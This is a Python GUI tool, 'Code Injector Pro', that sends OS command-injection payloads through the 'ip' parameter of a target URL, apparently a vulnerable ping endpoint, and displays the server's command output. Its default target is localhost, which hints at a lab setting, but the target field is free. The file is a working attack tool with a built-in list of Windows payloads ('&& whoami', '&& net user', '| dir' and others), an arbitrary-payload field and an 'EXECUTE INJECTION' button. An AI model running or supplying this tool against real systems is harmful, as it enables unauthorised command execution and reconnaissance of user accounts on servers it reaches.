import customtkinter as ctk
import requests
import threading
from datetime import datetime

# Set theme
ctk.set_appearance_mode("Dark")
ctk.set_default_color_theme("green")

class CodeInjectorApp(ctk.CTk):
    def __init__(self):
        super().__init__()

        self.title("NBG Code Injector - Advanced Network Tool")
        self.geometry("900x600")

        # Layout configuration
        self.grid_columnconfigure(0, weight=1)
        self.grid_rowconfigure(1, weight=1)

        # --- Header ---
        self.header_frame = ctk.CTkFrame(self, corner_radius=0)
        self.header_frame.grid(row=0, column=0, sticky="ew")
        
        self.title_label = ctk.CTkLabel(
            self.header_frame, 
            text="CODE INJECTOR PRO", 
            font=ctk.CTkFont(size=24, weight="bold", family="Roboto")
        )
        self.title_label.pack(pady=15, padx=20, anchor="w")

        # --- Main Content ---
        self.main_frame = ctk.CTkFrame(self, fg_color="transparent")
        self.main_frame.grid(row=1, column=0, sticky="nsew", padx=20, pady=20)
        
        self.main_frame.grid_columnconfigure(0, weight=1)
        self.main_frame.grid_columnconfigure(1, weight=2)
        self.main_frame.grid_rowconfigure(0, weight=1)

        # Left Panel: Controls
        self.control_panel = ctk.CTkFrame(self.main_frame)
        self.control_panel.grid(row=0, column=0, sticky="nsew", padx=(0, 10))

        self.target_label = ctk.CTkLabel(self.control_panel, text="Target Configuration", font=ctk.CTkFont(size=16, weight="bold"))
        self.target_label.pack(pady=(20, 10), padx=20, anchor="w")

        self.url_entry = ctk.CTkEntry(self.control_panel, placeholder_text="Target URL (e.g. http://127.0.0.1:5000)")
        self.url_entry.pack(pady=10, padx=20, fill="x")
        self.url_entry.insert(0, "http://127.0.0.1:5000/api/tool/ping")

        self.ip_param_label = ctk.CTkLabel(self.control_panel, text="Vulnerable Parameter (IP)", anchor="w")
        self.ip_param_label.pack(pady=(10, 0), padx=20, fill="x")
        
        self.ip_input = ctk.CTkEntry(self.control_panel, placeholder_text="Base IP (e.g. 8.8.8.8)")
        self.ip_input.pack(pady=5, padx=20, fill="x")
        self.ip_input.insert(0, "8.8.8.8")

        self.separator = ctk.CTkLabel(self.control_panel, text="-"*40, text_color="gray")
        self.separator.pack(pady=10)

        self.payload_label = ctk.CTkLabel(self.control_panel, text="Injection Payload", font=ctk.CTkFont(size=16, weight="bold"))
        self.payload_label.pack(pady=(10, 10), padx=20, anchor="w")

        # Common Windows payloads
        self.payloads = [
            "Custom Input",
            "&& dir",
            "&& whoami",
            "&& ipconfig",
            "&& net user",
            "| dir",
            "|| dir"
        ]
        self.payload_menu = ctk.CTkOptionMenu(self.control_panel, values=self.payloads, command=self.on_payload_change)
        self.payload_menu.pack(pady=10, padx=20, fill="x")
        self.payload_menu.set("&& dir")

        self.custom_payload_entry = ctk.CTkEntry(self.control_panel, placeholder_text="Custom Payload (e.g. && echo hacked)")
        self.custom_payload_entry.pack(pady=10, padx=20, fill="x")

        self.inject_btn = ctk.CTkButton(
            self.control_panel, 
            text="EXECUTE INJECTION", 
            fg_color="#D32F2F", 
            hover_color="#B71C1C",
            height=40,
            font=ctk.CTkFont(weight="bold"),
            command=self.start_injection
        )
        self.inject_btn.pack(pady=(30, 20), padx=20, fill="x", side="bottom")

        # Right Panel: Terminal Output
        self.output_panel = ctk.CTkFrame(self.main_frame)
        self.output_panel.grid(row=0, column=1, sticky="nsew")

        self.output_label = ctk.CTkLabel(self.output_panel, text="Terminal Output", font=ctk.CTkFont(size=14, weight="bold"))
        self.output_label.pack(pady=(10, 5), padx=10, anchor="w")

        self.console_output = ctk.CTkTextbox(self.output_panel, font=("Consolas", 14), text_color="#00FF00", fg_color="black")
        self.console_output.pack(pady=10, padx=10, fill="both", expand=True)
        self.log_message("System Ready. Waiting for target...")

    def on_payload_change(self, choice):
        if choice != "Custom Input":
            self.custom_payload_entry.delete(0, "end")
            self.custom_payload_entry.insert(0, choice)

    def log_message(self, message):
        timestamp = datetime.now().strftime("%H:%M:%S")
        self.console_output.insert("end", f"[{timestamp}] {message}\n")
        self.console_output.see("end")

    def start_injection(self):
        url = self.url_entry.get()
        base_ip = self.ip_input.get()
        injection = self.custom_payload_entry.get()
        
        full_payload = f"{base_ip}{injection}" # No space needed if user adds it, but let's be raw
        # Actually, usually there is a space injection, but for "8.8.8.8 && dir", the space is in the payload string I defined above.
        # Let's just concatenate directly.
        
        self.log_message(f"Sending Request to: {url}")
        self.log_message(f"Payload: {full_payload}")
        
        thread = threading.Thread(target=self.perform_request, args=(url, full_payload))
        thread.start()

    def perform_request(self, url, payload):
        try:
            # We are sending to the 'ip' parameter
            response = requests.get(url, params={'ip': payload}, timeout=10)
            
            self.console_output.insert("end", f"\n--- RESPONSE ({response.status_code}) ---\n")
            
            try:
                data = response.json()
                if 'output' in data:
                    self.console_output.insert("end", data['output'])
                elif 'error' in data:
                    self.console_output.insert("end", f"SERVER ERROR: {data['error']}")
                else:
                    self.console_output.insert("end", response.text)
            except:
                self.console_output.insert("end", response.text)
                
            self.console_output.insert("end", "\n--------------------------\n\n")
            self.console_output.see("end")
            
        except Exception as e:
            self.log_message(f"ERROR: {str(e)}")

if __name__ == "__main__":
    app = CodeInjectorApp()
    app.mainloop()
